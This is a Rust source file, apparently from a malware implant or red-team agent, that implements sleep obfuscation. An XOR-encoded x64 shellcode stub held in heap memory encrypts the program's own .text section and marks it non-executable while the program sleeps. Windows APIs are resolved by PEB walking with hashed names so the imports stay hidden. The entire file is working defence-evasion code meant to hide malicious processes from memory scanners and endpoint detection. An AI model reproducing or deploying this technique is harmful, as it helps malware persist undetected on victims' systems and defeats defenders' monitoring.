//! Sleep obfuscation via heap-resident callback stub.
//!
//! A small x64 shellcode stub is VirtualAlloc'd on the heap (outside the PE
//! image). When called directly from the main thread it:
//!   1. VirtualProtect(.text, PAGE_READWRITE)
//!   2. RtlEncryptMemory(.text, size, 0)  -- encrypt in-place
//!   3. WaitForSingleObject(evt, ms)      -- the actual sleep
//!   4. RtlDecryptMemory(.text, size, 0)  -- decrypt in-place
//!   5. VirtualProtect(.text, PAGE_EXECUTE_READ)
//!   6. SetEvent(done)                    -- signal completion
//!
//! Because the stub lives on the heap, it keeps executing while the .text
//! section is encrypted + non-executable. All APIs resolved via PEB walking.
//!
//! V2 uses RtlEncryptMemory / RtlDecryptMemory from ntdll.dll (never
//! forwarded). The stub is XOR-encrypted at compile time to avoid static
//! byte-pattern signatures. Only the .text section is targeted (not the
//! full image) so .data/.bss remain writable without needing RWX.
//! The stub page is allocated RW then flipped to RX before execution.

use core::ffi::c_void;
use super::api_resolve;

// -- DLL hashes ---------------------------------------------------------------
const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const NTDLL_HASH: u32 = api_resolve::djb2(b"ntdll.dll");

// -- Function hashes ----------------------------------------------------------
const VIRTUAL_PROTECT_HASH: u32 = api_resolve::djb2(b"VirtualProtect");
const VIRTUAL_ALLOC_HASH: u32 = api_resolve::djb2(b"VirtualAlloc");
const VIRTUAL_FREE_HASH: u32 = api_resolve::djb2(b"VirtualFree");
const CREATE_EVENT_A_HASH: u32 = api_resolve::djb2(b"CreateEventA");
const SET_EVENT_HASH: u32 = api_resolve::djb2(b"SetEvent");
const WAIT_SINGLE_OBJECT_HASH: u32 = api_resolve::djb2(b"WaitForSingleObject");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");
const GET_MODULE_HANDLE_A_HASH: u32 = api_resolve::djb2(b"GetModuleHandleA");
const RTL_ENCRYPT_MEMORY_HASH: u32 = api_resolve::djb2(b"RtlEncryptMemory");
const RTL_DECRYPT_MEMORY_HASH: u32 = api_resolve::djb2(b"RtlDecryptMemory");

// -- Memory protection constants ----------------------------------------------
const PAGE_READWRITE: u32 = 0x04;
const PAGE_EXECUTE_READ: u32 = 0x20;
const MEM_COMMIT_RESERVE: u32 = 0x3000;
const MEM_RELEASE: u32 = 0x8000;

/// Parameter block passed to the callback stub via RCX.
/// All pointers/values the stub needs, laid out at known offsets.
///
/// The USTRING slots (+0x38, +0x40) are unused padding kept for
/// layout stability.
#[repr(C)]
struct EkkoParams {
    fn_virtual_protect: u64,    // +0x00
    fn_encrypt: u64,            // +0x08 -- RtlEncryptMemory
    fn_wait_single_obj: u64,    // +0x10
    fn_set_event: u64,          // +0x18
    image_base: u64,            // +0x20
    image_size: u64,            // +0x28 -- rounded up to multiple of 8
    old_protect_ptr: u64,       // +0x30
    _pad_038: u64,              // +0x38 (was img_ustr_ptr)
    _pad_040: u64,              // +0x40 (was key_ustr_ptr)
    sleep_event: u64,           // +0x48
    sleep_ms: u64,              // +0x50
    done_event: u64,            // +0x58
    fn_decrypt: u64,            // +0x60 -- RtlDecryptMemory (NEW)
}

// -- XOR-encrypted shellcode stub ---------------------------------------------
//
// The stub receives RCX = EkkoParams* (Windows x64 calling convention) and uses
// a self-aligning prologue. It is stored XOR'd so the raw x64 bytes never
// appear as a contiguous static array in the binary.
//
// Plaintext disassembly (120 bytes):
//   push r15 / push r14 / mov r15,rcx / mov r14,rsp / and rsp,-16 / sub rsp,0x20
//   VP(.text, PAGE_READWRITE) -> RtlEncryptMemory -> WFSO(sleep)
//   -> RtlDecryptMemory -> VP(.text, PAGE_EXECUTE_READ) -> SetEvent(done)
//   mov rsp,r14 / pop r14 / pop r15 / ret

const STUB_XOR_KEY: u8 = 0x37;

const fn xor_stub(input: &[u8; 120]) -> [u8; 120] {
    let mut out = [0u8; 120];
    let mut i = 0;
    while i < 120 {
        out[i] = input[i] ^ STUB_XOR_KEY;
        i += 1;
    }
    out
}

// The plaintext stub with D2 fix applied: byte 92 is 0x20 (PAGE_EXECUTE_READ)
// instead of 0x40 (PAGE_EXECUTE_READWRITE). Only .text is targeted, so .data/.bss
// keep their own writable protections and don't need RWX.
const STUB_ENCRYPTED: [u8; 120] = xor_stub(&[
    0x41, 0x57,                         // push r15
    0x41, 0x56,                         // push r14
    0x49, 0x89, 0xCF,                   // mov r15, rcx
    0x49, 0x89, 0xE6,                   // mov r14, rsp
    0x48, 0x83, 0xE4, 0xF0,             // and rsp, -16
    0x48, 0x83, 0xEC, 0x20,             // sub rsp, 0x20
    0x49, 0x8B, 0x4F, 0x20,             // mov rcx, [r15+0x20]
    0x49, 0x8B, 0x57, 0x28,             // mov rdx, [r15+0x28]
    0x41, 0xB8, 0x04, 0x00, 0x00, 0x00, // mov r8d, 4          ; PAGE_READWRITE
    0x4D, 0x8B, 0x4F, 0x30,             // mov r9, [r15+0x30]
    0x41, 0xFF, 0x57, 0x00,             // call [r15+0x00]      ; VirtualProtect
    0x49, 0x8B, 0x4F, 0x20,             // mov rcx, [r15+0x20]
    0x41, 0x8B, 0x57, 0x28,             // mov edx, [r15+0x28]
    0x45, 0x31, 0xC0,                   // xor r8d, r8d
    0x41, 0xFF, 0x57, 0x08,             // call [r15+0x08]      ; RtlEncryptMemory
    0x49, 0x8B, 0x4F, 0x48,             // mov rcx, [r15+0x48]
    0x49, 0x8B, 0x57, 0x50,             // mov rdx, [r15+0x50]
    0x41, 0xFF, 0x57, 0x10,             // call [r15+0x10]      ; WaitForSingleObject
    0x49, 0x8B, 0x4F, 0x20,             // mov rcx, [r15+0x20]
    0x41, 0x8B, 0x57, 0x28,             // mov edx, [r15+0x28]
    0x45, 0x31, 0xC0,                   // xor r8d, r8d
    0x41, 0xFF, 0x57, 0x60,             // call [r15+0x60]      ; RtlDecryptMemory
    0x49, 0x8B, 0x4F, 0x20,             // mov rcx, [r15+0x20]
    0x49, 0x8B, 0x57, 0x28,             // mov rdx, [r15+0x28]
    0x41, 0xB8, 0x20, 0x00, 0x00, 0x00, // mov r8d, 0x20       ; PAGE_EXECUTE_READ
    0x4D, 0x8B, 0x4F, 0x30,             // mov r9, [r15+0x30]
    0x41, 0xFF, 0x57, 0x00,             // call [r15+0x00]      ; VirtualProtect
    0x49, 0x8B, 0x4F, 0x58,             // mov rcx, [r15+0x58]
    0x41, 0xFF, 0x57, 0x18,             // call [r15+0x18]      ; SetEvent
    0x4C, 0x89, 0xF4,                   // mov rsp, r14
    0x41, 0x5E,                         // pop r14
    0x41, 0x5F,                         // pop r15
    0xC3,                               // ret
]);

fn decode_stub() -> [u8; 120] {
    let mut stub = STUB_ENCRYPTED;
    for b in stub.iter_mut() {
        *b ^= STUB_XOR_KEY;
    }
    stub
}

type VirtualAllocFn = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
type VirtualProtectFn = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
type VirtualFreeFn = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
type CreateEventAFn = unsafe extern "system" fn(*mut c_void, i32, i32, *const u8) -> *mut c_void;
type CloseHandleFn = unsafe extern "system" fn(*mut c_void) -> i32;
type GetModuleHandleAFn = unsafe extern "system" fn(*const u8) -> *mut c_void;

pub fn obfuscated_sleep(duration_ms: u64) {
    if duration_ms == 0 {
        return;
    }
    unsafe {
        if ekko_sleep(duration_ms as u32).is_err() {
            fallback_sleep(duration_ms);
        }
    }
}

unsafe fn ekko_sleep(sleep_ms: u32) -> Result<(), ()> {
    let kernel32 = api_resolve::get_module_by_hash(KERNEL32_HASH).ok_or(())?;
    let ntdll = api_resolve::get_module_by_hash(NTDLL_HASH).ok_or(())?;

    macro_rules! resolve {
        ($m:expr, $h:expr) => { api_resolve::get_export_by_hash($m, $h).ok_or(())? };
    }

    let fn_valloc: VirtualAllocFn = core::mem::transmute(resolve!(kernel32, VIRTUAL_ALLOC_HASH));
    let fn_vprotect: VirtualProtectFn = core::mem::transmute(resolve!(kernel32, VIRTUAL_PROTECT_HASH));
    let fn_vfree: VirtualFreeFn = core::mem::transmute(resolve!(kernel32, VIRTUAL_FREE_HASH));
    let fn_create_event: CreateEventAFn = core::mem::transmute(resolve!(kernel32, CREATE_EVENT_A_HASH));
    let fn_close: CloseHandleFn = core::mem::transmute(resolve!(kernel32, CLOSE_HANDLE_HASH));
    let fn_gmh: GetModuleHandleAFn = core::mem::transmute(resolve!(kernel32, GET_MODULE_HANDLE_A_HASH));

    let ptr_vp = resolve!(kernel32, VIRTUAL_PROTECT_HASH) as u64;
    let ptr_wfso = resolve!(kernel32, WAIT_SINGLE_OBJECT_HASH) as u64;
    let ptr_set_event = resolve!(kernel32, SET_EVENT_HASH) as u64;

    let ptr_encrypt = resolve!(ntdll, RTL_ENCRYPT_MEMORY_HASH) as u64;
    let ptr_decrypt = resolve!(ntdll, RTL_DECRYPT_MEMORY_HASH) as u64;

    // -- Find .text section boundaries ----------------------------------------
    // Only encrypt/protect the .text section, not the full image. This lets
    // .data/.bss keep their writable protection and avoids needing RWX on
    // restore — PAGE_EXECUTE_READ suffices for .text.
    let image_base = fn_gmh(core::ptr::null()) as *mut u8;
    if image_base.is_null() { return Err(()); }
    let e_lfanew = *(image_base.add(0x3C) as *const i32);
    let nt = image_base.offset(e_lfanew as isize);
    let file_header = nt.add(4); // skip PE signature
    let num_sections = *(file_header.add(2) as *const u16);
    let size_optional = *(file_header.add(16) as *const u16) as usize;
    let first_section = file_header.add(20 + size_optional);

    let mut text_rva: u32 = 0;
    let mut text_vsize: u32 = 0;
    let mut found_text = false;
    for i in 0..num_sections as usize {
        let sec = first_section.add(i * 40);
        let name = core::slice::from_raw_parts(sec, 8);
        if name.starts_with(b".text\0") {
            text_vsize = *(sec.add(8) as *const u32);
            text_rva = *(sec.add(12) as *const u32);
            found_text = true;
            break;
        }
    }
    if !found_text { return Err(()); }

    let text_base = image_base.add(text_rva as usize);
    let text_size = ((text_vsize as usize) + 7) & !7; // round to 8 for RtlEncryptMemory

    // -- Heap-allocate everything the stub touches ----------------------------
    let mut old_protect = Box::new(0u32);

    let h_event = fn_create_event(core::ptr::null_mut(), 0, 0, core::ptr::null());
    if h_event.is_null() { return Err(()); }

    let h_sleep_event = fn_create_event(core::ptr::null_mut(), 0, 0, core::ptr::null());
    if h_sleep_event.is_null() { fn_close(h_event); return Err(()); }

    // -- Allocate stub page as RW, copy, then flip to RX ----------------------
    let stub_mem = fn_valloc(
        core::ptr::null_mut(), 4096, MEM_COMMIT_RESERVE, PAGE_READWRITE,
    );
    if stub_mem.is_null() {
        fn_close(h_event); fn_close(h_sleep_event);
        return Err(());
    }

    let decoded = decode_stub();
    core::ptr::copy_nonoverlapping(
        decoded.as_ptr(), stub_mem as *mut u8, decoded.len(),
    );

    let mut stub_old_prot: u32 = 0;
    fn_vprotect(stub_mem, 4096, PAGE_EXECUTE_READ, &mut stub_old_prot);

    // -- Build params block ---------------------------------------------------
    let mut params = Box::new(EkkoParams {
        fn_virtual_protect: ptr_vp,
        fn_encrypt: ptr_encrypt,
        fn_wait_single_obj: ptr_wfso,
        fn_set_event: ptr_set_event,
        image_base: text_base as u64,
        image_size: text_size as u64,
        old_protect_ptr: &mut *old_protect as *mut u32 as u64,
        _pad_038: 0,
        _pad_040: 0,
        sleep_event: h_sleep_event as u64,
        sleep_ms: sleep_ms as u64,
        done_event: h_event as u64,
        fn_decrypt: ptr_decrypt,
    });

    // -- Call the stub directly on the main thread ----------------------------
    type StubFn = unsafe extern "C" fn(*mut c_void);
    let stub_fn: StubFn = core::mem::transmute(stub_mem);
    stub_fn(&mut *params as *mut EkkoParams as *mut c_void);

    // -- Cleanup --------------------------------------------------------------
    fn_vfree(stub_mem, 0, MEM_RELEASE);
    fn_close(h_event);
    fn_close(h_sleep_event);

    drop(params);
    drop(old_protect);

    Ok(())
}

fn fallback_sleep(duration_ms: u64) {
    std::thread::sleep(std::time::Duration::from_millis(duration_ms));
}
